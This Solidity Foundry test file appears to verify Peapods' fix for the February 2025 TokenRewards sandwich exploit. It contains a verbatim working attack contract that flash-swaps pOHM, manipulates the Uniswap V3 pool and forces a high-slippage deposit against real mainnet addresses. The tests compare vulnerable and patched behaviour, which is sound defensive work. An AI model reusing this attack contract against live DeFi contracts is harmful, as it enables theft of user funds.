// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "forge-std/Test.sol";
import "../interface.sol";

// Patch verification for the Peapods Finance TokenRewards exploit (Feb 2025).
//
// The fix (patch/fix.diff) is Peapods' own commit 9f2f035: depositFromPairedLpToken()
// rejects `_slippageOverride > 200` (20%) with MAXSLIP, and the catch-branch slippage
// escalation stops at 20%. The patched runtime in patch/runtime/<address>.hex is the
// patched source (patch/src/...) compiled with the on-chain contract's exact compiler
// settings, immutables carried over; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2025-02-PeapodsFinance_exp --match-path test/PeapodsFinance_patch.sol -vv

address constant P_OHM = 0x88E08adB69f2618adF1A3FF6CC43c671612D1ca4;
address constant P_PEAS = 0x02f92800F57BCD74066F5709F1Daa1A4302Df875;
address constant P_TOKEN_REWARDS = 0x7d48D6D775FaDA207291B37E3eaA68Cc865bf9Eb;
address constant P_V2_PAIR = 0x80e9C48ec41AF7a0Ed6Cf4f3ac979f3538021608;
address constant P_V3_ROUTER = 0xE592427A0AEce92De3Edee1F18E0157C05861564;
address constant P_V3_POOL = 0x5207BC61c2717EE9C385B93d3B8BeeA159ddF02E;

interface ITokenRewardsPatch {
    function depositFromPairedLpToken(uint256 _amountTknDepositing, uint256 _slippageOverride) external;
    function rewardsDeposited() external view returns (uint256);
}

/// The DeFiHackLabs attack from test/PeapodsFinance_exp.sol (AttackerC), copied verbatim
/// under another name so it can run against both versions.
contract PeapodsAttacker {
    address attacker;

    constructor(address _attacker) {
        attacker = _attacker;
    }

    function attack() public {
        IUniswapV2Pair(P_V2_PAIR).swap(0, 9_420_000_000_000_000_000_000, address(this), hex"61");

        uint256 balanceOfpOHM = IERC20(P_OHM).balanceOf(address(this));
        IERC20(P_OHM).transfer(attacker, balanceOfpOHM);
    }

    function uniswapV2Call(address, uint256, uint256 amount1, bytes calldata) external {
        IERC20(P_OHM).approve(P_V3_ROUTER, amount1);
        Uni_Router_V3(P_V3_ROUTER).exactInputSingle(
            Uni_Router_V3.ExactInputSingleParams({
                tokenIn: P_OHM,
                tokenOut: P_PEAS,
                fee: 10_000,
                recipient: address(this),
                deadline: block.timestamp + 100,
                amountIn: amount1,
                amountOutMinimum: 1,
                sqrtPriceLimitX96: 0
            })
        );

        ITokenRewardsPatch(P_TOKEN_REWARDS).depositFromPairedLpToken(0, 999);

        uint256 balanceOfPEAS = IERC20(P_PEAS).balanceOf(address(this));
        IERC20(P_PEAS).approve(P_V3_ROUTER, balanceOfPEAS);
        Uni_Router_V3(P_V3_ROUTER).exactInputSingle(
            Uni_Router_V3.ExactInputSingleParams({
                tokenIn: P_PEAS,
                tokenOut: P_OHM,
                fee: 10_000,
                recipient: address(this),
                deadline: block.timestamp + 100,
                amountIn: balanceOfPEAS,
                amountOutMinimum: 1,
                sqrtPriceLimitX96: 0
            })
        );

        IERC20(P_OHM).transfer(P_V2_PAIR, 9_448_345_035_105_315_947_844);
    }
}

contract PeapodsFinancePatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x7d48d6d775fada207291b37e3eaa68cc865bf9eb.hex";
    address attacker = makeAddr("attacker");
    // The fork state already has code at the CREATE address the attack contract would get
    // (CreateCollision), so it is deployed with CREATE2.
    bytes32 constant SALT = bytes32(uint256(0x9eaf));

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 21_800_591 - 1);
        vm.label(P_OHM, "pOHM");
        vm.label(P_PEAS, "PEAS");
        vm.label(P_TOKEN_REWARDS, "TokenRewards");
        vm.label(P_V2_PAIR, "Uniswap V2: Pair");
        vm.label(P_V3_ROUTER, "Uniswap V3: Router");
        vm.label(P_V3_POOL, "Uniswap V3: pOHM/PEAS");
    }

    function _applyPatch() internal {
        vm.etch(P_TOKEN_REWARDS, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _pohm(address who) internal view returns (uint256) {
        return IERC20(P_OHM).balanceOf(who);
    }

    /// Control: on the original code the attack nets ~141.11 pOHM.
    function test_vulnerable_attackerProfits() public {
        uint256 rewardsBefore = _pohm(P_TOKEN_REWARDS);
        vm.startPrank(attacker);
        PeapodsAttacker attC = new PeapodsAttacker{salt: SALT}(attacker);
        attC.attack();
        vm.stopPrank();
        emit log_named_decimal_uint("vulnerable: TokenRewards pOHM before", rewardsBefore, 18);
        emit log_named_decimal_uint("vulnerable: TokenRewards pOHM after", _pohm(P_TOKEN_REWARDS), 18);
        emit log_named_decimal_uint("vulnerable: attacker pOHM profit", _pohm(attacker), 18);
        assertGt(_pohm(attacker), 140 ether, "vulnerable TokenRewards is sandwiched");
        assertEq(_pohm(P_TOKEN_REWARDS), 0, "whole pOHM balance force-sold");
    }

    /// Patched: the same attack reverts with MAXSLIP and nothing moves.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 rewardsBefore = _pohm(P_TOKEN_REWARDS);
        uint256 poolPohmBefore = _pohm(P_V3_POOL);
        uint256 pairPohmBefore = _pohm(P_V2_PAIR);

        vm.startPrank(attacker);
        PeapodsAttacker attC = new PeapodsAttacker{salt: SALT}(attacker);
        vm.expectRevert(bytes("MAXSLIP"));
        attC.attack();
        vm.stopPrank();

        emit log_named_decimal_uint("patched: TokenRewards pOHM", _pohm(P_TOKEN_REWARDS), 18);
        emit log_named_decimal_uint("patched: attacker pOHM", _pohm(attacker), 18);
        assertEq(_pohm(attacker), 0, "attacker gains nothing");
        assertEq(_pohm(P_TOKEN_REWARDS), rewardsBefore, "TokenRewards keeps its pOHM");
        assertEq(_pohm(P_V3_POOL), poolPohmBefore, "V3 pool untouched");
        assertEq(_pohm(P_V2_PAIR), pairPohmBefore, "V2 pair untouched");
    }

    /// Patched: even the largest allowed override (200 = 20%) cannot force the sale into a
    /// skewed pool. The TWAP-based minimum-out makes the swap fail; the try/catch keeps the pOHM.
    function test_patched_maxOverrideCannotForceBadSale() public {
        _applyPatch();
        uint256 rewardsBefore = _pohm(P_TOKEN_REWARDS);
        uint256 depositedBefore = ITokenRewardsPatch(P_TOKEN_REWARDS).rewardsDeposited();

        // Skew the pool exactly as the attack does (9,420 pOHM dumped into the V3 pool).
        deal(P_OHM, address(this), 9_420 ether);
        IERC20(P_OHM).approve(P_V3_ROUTER, 9_420 ether);
        Uni_Router_V3(P_V3_ROUTER).exactInputSingle(
            Uni_Router_V3.ExactInputSingleParams({
                tokenIn: P_OHM,
                tokenOut: P_PEAS,
                fee: 10_000,
                recipient: address(this),
                deadline: block.timestamp + 100,
                amountIn: 9_420 ether,
                amountOutMinimum: 1,
                sqrtPriceLimitX96: 0
            })
        );

        vm.expectRevert(bytes("MAXSLIP"));
        ITokenRewardsPatch(P_TOKEN_REWARDS).depositFromPairedLpToken(0, 201);

        ITokenRewardsPatch(P_TOKEN_REWARDS).depositFromPairedLpToken(0, 200);
        emit log_named_decimal_uint("patched, skewed pool, override 200: TokenRewards pOHM", _pohm(P_TOKEN_REWARDS), 18);
        assertEq(_pohm(P_TOKEN_REWARDS), rewardsBefore, "no pOHM sold at the manipulated price");
        assertEq(ITokenRewardsPatch(P_TOKEN_REWARDS).rewardsDeposited(), depositedBefore, "no rewards booked");
    }

    /// Patched: the routine conversion still works on an unmanipulated pool, with any override
    /// up to the 20% cap; one above the cap is rejected.
    function test_patched_honestConversionStillWorks() public {
        _applyPatch();
        uint256 rewardsBefore = _pohm(P_TOKEN_REWARDS);
        uint256 depositedBefore = ITokenRewardsPatch(P_TOKEN_REWARDS).rewardsDeposited();
        address keeper = makeAddr("keeper");

        vm.prank(keeper);
        vm.expectRevert(bytes("MAXSLIP"));
        ITokenRewardsPatch(P_TOKEN_REWARDS).depositFromPairedLpToken(0, 201);

        vm.prank(keeper);
        ITokenRewardsPatch(P_TOKEN_REWARDS).depositFromPairedLpToken(0, 200);

        uint256 deposited = ITokenRewardsPatch(P_TOKEN_REWARDS).rewardsDeposited() - depositedBefore;
        emit log_named_decimal_uint("honest: pOHM converted (incl. 5% admin fee)", rewardsBefore - _pohm(P_TOKEN_REWARDS), 18);
        emit log_named_decimal_uint("honest: PEAS rewards deposited (after 5% burn)", deposited, 18);
        assertEq(_pohm(P_TOKEN_REWARDS), 0, "whole pOHM balance converted");
        assertGt(deposited, 1_000 ether, "PEAS rewards credited to stakers at a fair price");
    }
}
